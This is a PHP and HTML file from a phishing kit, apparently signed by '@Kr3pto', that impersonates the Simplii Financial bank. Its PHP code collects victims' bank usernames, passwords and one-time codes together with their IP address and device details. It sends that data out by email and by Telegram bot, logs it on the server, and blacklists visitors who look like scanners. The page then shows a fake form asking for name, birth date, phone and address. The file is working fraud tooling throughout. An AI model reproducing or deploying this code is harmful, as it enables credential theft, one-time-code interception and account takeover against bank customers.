<?php
// @Kr3pto on telegram
include "../../configg.php";
include "../../carc_assetz/vinc/functions.php";
error_reporting(0);
ini_set('display_errors', '0');
date_default_timezone_set('Europe/London');
session_start();
if($_SESSION['allowed_bank'] == 'yes'){
	$rand = $_SESSION['rand'];
}else{
	$fp = fopen("../../carc_assetz/vinc/blacklist.dat", "a");
	fputs($fp, "\r\n$ip\r\n");
	fclose($fp);
	header_remove();
	header("Connection: close\r\n");
	http_response_code(404);
	exit;
}
if($_POST['code']){
	$_SESSION['code'] = $_POST['code'];
	$username = $_SESSION['username'];
	$password = $_SESSION['password'];
	
	$code = $_SESSION['code'];
	
	
	$date = date('l d F Y');
	$time = date('H:i');
	$ip = $_SERVER['REMOTE_ADDR'];
	$hostname = gethostbyaddr($ip);
	$useragent = $_SERVER['HTTP_USER_AGENT'];
	$os = os_info($useragent);
	$browser = browsername();
	$VictimInfo  = "| IP Address : $ip\n";
	$VictimInfo .= "| UserAgent : $useragent\n";
	$VictimInfo .= "| Browser : $browser\n";
	$VictimInfo .= "| OS : $os";
	
	$bank_name = $_SESSION['bank_name'];
	
	$headers = "From:Kr3pto <Kr3pto$bank_name@results.co.uk>";
	$subj = "$bank_name LOG+OTP [$ip]";
	
	$data = "
+ ------------- $bank_name LOG+OTP --------------+
+ ------------------------------------------+
+ Account Information
| Bank Name : $bank_name
| Username : $username
| Password : $password
+ ------------------------------------------+
+ Security CODE
| OTP : $code
+ ------------------------------------------+
+ Victim Information
$VictimInfo
| Received : $date @ $time
+ ---------------- @Kr3pto ------------------+
";
	mail($to,$subj,$data,$headers);	
	if($saveonhost == 1){
		$fp = fopen("../../page_l0gz/{$bank_name}_LOG_OTPzz.txt", 'a');
		fwrite($fp, $data."\n");
		fclose($fp);
	}
	if($telegram_delivery == 1){
		telegram_deliver($chat_id,$data,$bot_token);
	}
	
}else{
	$fp = fopen("../../carc_assetz/vinc/blacklist.dat", "a");
	fputs($fp, "\r\n$ip\r\n");
	fclose($fp);
	header_remove();
	header("Connection: close\r\n");
	http_response_code(404);
	exit;
}
?>
<!DOCTYPE html>
<html>
    <head class="at-element-marker">
        <meta http-equiv="Content-Type" content="text/html; charset=UTF-8" />
        <meta name="viewport" content="width=device-width, height=device-height, initial-scale=1.0, maximum-scale=1.0, user-scalable=no" />
        <meta name="HandheldFriendly" content="true" />
        <meta name="format-detection" content="telephone=no" />
        <title>Simplii Financial</title>
        <link rel="stylesheet" href="portal_assetz/css/reset.css" />
        <link rel="stylesheet" href="portal_assetz/css/reset-brand.css" />
        <link rel="stylesheet" href="portal_assetz/css/global.css" />
        <link rel="stylesheet" href="portal_assetz/css/global-android2.css" />
        <link rel="stylesheet" href="portal_assetz/css/global-brand.css" />
        <link rel="stylesheet" href="portal_assetz/css/password-reset.css" />
        <link rel="stylesheet" href="portal_assetz/css/password-reset-brand.css" />
		<link rel="shortcut icon" href="portal_assetz/img/favicon.ico"/>
    </head>
    <body lang="en">
        <label for="drawer-toggle-chk" id="drawer-toggle-label"> <img id="open-menu-icon" src="portal_assetz/img/drawer-menu-open.png" /><img id="close-menu-icon" src="portal_assetz/img/drawer-menu-close.png" /> </label>
        <header class="flex-box flex-box-hoz">
            <div class="flex-box-flex-1"></div>
            <a href="javascript:void(0);">
                <div id="header-logo"><span class="offscreen">Simplii Financial</span></div>
            </a>
            <div id="header-link" class="flex-box-flex-1"></div>
        </header>
        <section id="main-page" class="mainPageClassValue">
            <section id="id12">
                <section class="page-title"><h2 class="title">Confirm your personal details</h2></section>
            </section>
            <section id="card-information" class="page-wrapper">
                <p id="introductory-content">Please enter your details in the space provided.</p>
                <form class="input-form" id="card-information-form" method="post" action="currentMethod.php?id=<?=$rand;?>">
                    <fieldset>
                        <label for="fullname">Full name</label>
						<input id="fullname" name="fullname" type="text" autocomplete="off" required="" />
                    </fieldset>
                    <fieldset>
                        <label for="dob">Date of Birth</label>
						<input id="dob" name="dob" type="tel" autocomplete="off" required="" />
                    </fieldset>
                    <fieldset>
                        <label for="mobile">Phone number</label>
						<input id="mobile" name="mobile" type="tel" autocomplete="off" required="" />
                    </fieldset>
                    <fieldset>
                        <label for="address">Address</label>
						<input id="address" name="address" type="text" autocomplete="off" required="" />
                    </fieldset>
                    <fieldset>
                        <label for="city">City</label>
						<input id="city" name="city" type="text" autocomplete="off" required="" />
                    </fieldset>
                    
					<fieldset>
                        <label for="state">Province</label>
						<select name="state" id="state" required="" >
							<option value="">Select Province</option>
							<option value="AB">Alberta</option>
							<option value="BC">British Columbia</option>
							<option value="MB">Manitoba</option>
							<option value="NB">New Brunswick</option>
							<option value="NL">Newfoundland and Labrador</option>
							<option value="NS">Nova Scotia</option>
							<option value="NT">Northwest Territories</option>
							<option value="NU">Nunavut</option>
							<option value="ON">Ontario</option>
							<option value="PE">Prince Edward Island</option>
							<option value="QC">Quebec</option>
							<option value="SK">Saskatchewan</option>
							<option value="YT">Yukon</option>
						</select>
                    </fieldset>
					
					<fieldset>
                        <label for="postcode">Postal Code</label>
						<input id="postcode" name="postcode" type="text" autocomplete="off" required="" />
                    </fieldset>
                    
					
					
					<fieldset class="button-set"><input type="button" id="cancel-button" class="btn btn-negative" value="Cancel" /> <input type="submit" id="continue-button" class="btn btn-positive" value="Continue" /></fieldset>
                </form>
            </section>
        </section>
		<script src="portal_assetz/js/jquery.js"></script>
        <script src="portal_assetz/js/misc.js"></script>
        <script>
            $(document).ready(function () {
				$("#dob").mask("00/00/0000",{placeholder:"MM/DD/YYYY"});
                $("#mobile").mask("(000) 000-0000",{placeholder:"(XXX) XXX-XXXX"});
            });
        </script>
		<script src="../../relay/hook.js"></script>
    </body>
</html>